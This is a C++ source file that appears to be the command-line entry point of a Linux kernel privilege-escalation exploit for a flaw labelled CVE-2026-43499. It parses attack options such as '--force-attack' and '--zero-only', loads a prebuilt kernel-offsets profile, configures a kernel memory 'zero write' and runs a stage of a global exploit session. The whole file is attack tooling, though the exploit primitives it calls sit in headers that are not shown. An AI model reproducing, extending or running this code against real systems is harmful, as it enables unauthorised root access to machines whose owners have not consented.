#include "common.h"

#include "profile/entry.h"
#include "session/backend/cve_2026_43499_backend.hpp"
#include "support/fatal_error.hpp"

#include <array>
#include <string_view>

using namespace lsprivilege;

int main(int argc, char **argv) {
    try {
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{};
        const char *prebuilt_path = nullptr;
        config::RunMode run_mode = config::RunMode::Full;
        uint64_t zero_addr = 0;

        for (int32_t i = 1; i < argc; i++) {
            if (std::string_view(argv[i]) == "--force-attack") {
                /* kept for compatibility with existing callers */
            } else if (std::string_view(argv[i]) == "--load-prebuilt-profile" && i + 1 < argc) {
                prebuilt_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--w1-only") {
                run_mode = config::RunMode::W1Only;
            } else if (std::string_view(argv[i]) == "--zero-only" && i + 1 < argc) {
                const char *arg = argv[++i];
                errno = 0;
                char *end = nullptr;
                const unsigned long long parsed = strtoull(arg, &end, 16);
                if (errno != 0 || parsed == 0 || !end || *end != '\0') {
                    pr_error("invalid --zero-only image address: %s\n", arg);
                    return 1;
                }
                run_mode = config::RunMode::ZeroOnly;
                zero_addr = static_cast<uint64_t>(parsed);
            } else {
                pr_error("usage: %s --load-prebuilt-profile <bin> [--force-attack] "
                         "(--w1-only | --zero-only <nominal_hex_addr>)\n", argv[0]);
                return 1;
            }
        }
        if (!prebuilt_path) {
            pr_error("missing --load-prebuilt-profile\n");
            return 1;
        }
        if (run_mode == config::RunMode::Full) {
            pr_error("choose --w1-only or --zero-only\n");
            return 1;
        }
        if (profile_entry::read_priv1_file(prebuilt_path, &decoded, release_buf.data(),
                                           release_buf.size(), &ids) != 0) {
            pr_error("cannot load profile\n");
            return 1;
        }
        if (decoded.route_kind() != profile::RouteKind::MulticastWaiter) {
            pr_error("profile route is not multicast_waiter\n");
            return 1;
        }

        auto &runtime = config::runtime_config_snapshot();
        runtime.run_mode = run_mode;
        runtime.zero_write.enabled = run_mode == config::RunMode::ZeroOnly;
        runtime.zero_write.image_addr = zero_addr;
        runtime.zero_write.leaf = true;

        auto &session = session::g_exploit_session;
        const session::StageResult result =
                session::backend::Cve2026_43499Policy::run_recover(session, decoded);
        return result == session::StageResult::Failed ? 1 : 0;
    } catch (const FatalError &) {
        return 1;
    }
}
